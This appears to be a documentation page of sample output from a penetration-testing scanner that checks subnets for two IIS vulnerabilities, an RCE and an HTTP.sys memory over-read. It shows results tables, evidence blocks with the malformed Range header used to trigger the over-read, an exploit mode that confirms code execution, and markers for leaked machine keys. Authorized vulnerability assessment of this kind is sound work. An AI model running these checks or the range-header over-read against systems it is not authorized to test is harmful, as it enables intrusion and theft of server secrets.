# Sample output

Representative runs for a pentest report. Output below is shown as plain text;
in a terminal (or with `--color always`) the states are colour-coded:

| Element | Colour |
|---------|--------|
| `VULNERABLE` | **red, bold** |
| `EXPLOITED` (internal edition, command ran) | **bright red, bold** |
| `CRITICAL` severity | **bright red, bold** |
| `HIGH` severity | **magenta, bold** |
| `not vuln` | green |
| `error` | yellow |
| banner | cyan |
| authorized-use notice | yellow |

The banner and status lines (`[*] …`) are written to **stderr**; the results
table and `--list` output go to **stdout**, so you can redirect them separately
(e.g. `... --list > vuln-hosts.txt`). By default only vulnerable/error rows are
shown — add `--show-all` for every host. Exit code is **1** when anything is
vulnerable, **0** otherwise.

---

## Multiple subnets — confirmed

Targets can be any comma-separated mix of subnets, ranges and hosts. Expansion is
shown with `--dry-run` (no traffic sent):

```text
$ python -m iis_sentinel 10.0.0.0/24,10.0.5.0/24,10.0.9.10-20 --dry-run
[*] targets: 519 host(s); CVEs: nemesiis, iis2bleed
[*] dry-run: 1557 endpoint check(s) planned; no traffic sent.
```

(Two /24 subnets = 254 + 254 usable hosts, plus an 11-host range = 519 hosts.
Closed 80/443 ports are dropped by a fast TCP preflight before any CVE check, so
only live web endpoints are actually probed.)

---

## 1) Two subnets — NemesIIS only (CVE-2026-142748)

```text
$ python -m iis_sentinel 10.0.0.0/24,10.0.5.0/24 --cve nemesiis

  IIS-Sentinel scan results
  STATUS      SEVERITY  CVE              ENDPOINT                  PROOF
  ----------------------------------------------------------------------------------------------------
  VULNERABLE  CRITICAL  CVE-2026-142748  https://10.0.0.21:443     RCE confirmed (injected code ran); host machine name = CORP-WEB01
  VULNERABLE  CRITICAL  CVE-2026-142748  https://10.0.5.37:443     RCE confirmed (injected code ran); host machine name = APP-IIS07
  ----------------------------------------------------------------------------------------------------
  2 vulnerable  |  2 critical  |  41 checks
```

With `--exploit` (still non-destructive — proof detail only):

```text
  === evidence ===
  [CVE-2026-142748] https://10.0.0.21:443
      machine_name: CORP-WEB01
      winsxs: x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8
      page: default.aspx
      aspnet_build: 4.0.15713.0
      status: 200
      channel: body
  [CVE-2026-142748] https://10.0.5.37:443
      machine_name: APP-IIS07
      winsxs: amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f
      page: default.aspx
      aspnet_build: 4.0.15806.0
      status: 200
      channel: body
```

---

## 2) Two subnets — IIS2BLEED only (CVE-2026-145705)

```text
$ python -m iis_sentinel 10.0.0.0/24,10.0.5.0/24 --cve iis2bleed

  IIS-Sentinel scan results
  STATUS      SEVERITY  CVE              ENDPOINT                  PROOF
  ----------------------------------------------------------------------------------------------------
  VULNERABLE  HIGH      CVE-2026-145705  https://10.0.0.21:443     HTTP.sys memory disclosure confirmed (inverted range 256-254/27487; 256 bytes over-read via /iisstart.png)
  VULNERABLE  HIGH      CVE-2026-145705  https://10.0.5.50:443     HTTP.sys memory disclosure confirmed (inverted range 512-510/18044; 512 bytes over-read via /favicon.ico)
  ----------------------------------------------------------------------------------------------------
  2 vulnerable  |  2 high  |  33 checks
```

With `--exploit` (signature + presence-only secret markers; no bytes dumped
unless you add `--leak-sample N`):

```text
  === evidence ===
  [CVE-2026-145705] https://10.0.0.21:443
      vehicle: /iisstart.png
      vehicle_size: 27487
      range: bytes=27487-,256-
      signature: bytes 256-254/27487
      overread_bytes: 256
      range_sanity_ok: True
      leak_markers: {'configuration': True, 'machineKey': True, 'validationKey': True, 'connectionString': False}
```

---

## 3) Two subnets — both CVEs (default)

```text
$ python -m iis_sentinel 10.0.0.0/24,10.0.5.0/24

  IIS-Sentinel scan results
  STATUS      SEVERITY  CVE              ENDPOINT                  PROOF
  ----------------------------------------------------------------------------------------------------
  VULNERABLE  CRITICAL  CVE-2026-142748  https://10.0.0.21:443     RCE confirmed (injected code ran); host machine name = CORP-WEB01
  VULNERABLE  HIGH      CVE-2026-145705  https://10.0.0.21:443     HTTP.sys memory disclosure confirmed (inverted range 256-254/27487; 256 bytes over-read via /iisstart.png)
  VULNERABLE  CRITICAL  CVE-2026-142748  https://10.0.5.37:443     RCE confirmed (injected code ran); host machine name = APP-IIS07
  VULNERABLE  HIGH      CVE-2026-145705  https://10.0.5.50:443     HTTP.sys memory disclosure confirmed (inverted range 512-510/18044; 512 bytes over-read via /favicon.ico)
  ----------------------------------------------------------------------------------------------------
  4 vulnerable  |  2 critical  |  2 high  |  74 checks
```

(Note 10.0.0.21 appears twice — it is vulnerable to **both** CVEs.)

---

## `--list` (just the vulnerable endpoints, pipeable)

```text
$ python -m iis_sentinel 10.0.0.0/24,10.0.5.0/24 --list
https://10.0.0.21:443
https://10.0.5.37:443
https://10.0.5.50:443
```

## JSON report (`-o findings.json`)

```json
[
  {
    "cve": "CVE-2026-142748",
    "name": "NemesIIS",
    "host": "10.0.0.21",
    "port": 443,
    "scheme": "https",
    "severity": "CRITICAL",
    "status": "vulnerable",
    "proof": "RCE confirmed (injected code ran); host machine name = CORP-WEB01",
    "detail": {
      "machine_name": "CORP-WEB01",
      "winsxs": "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
      "page": "default.aspx",
      "aspnet_build": "4.0.15713.0",
      "status": 200,
      "channel": "body"
    },
    "error": null
  }
]
```

> The IPs/hostnames/machine names above are illustrative. Check counts depend on
> how many hosts have 80/443 open. Re-run after patching to confirm the findings
> clear.
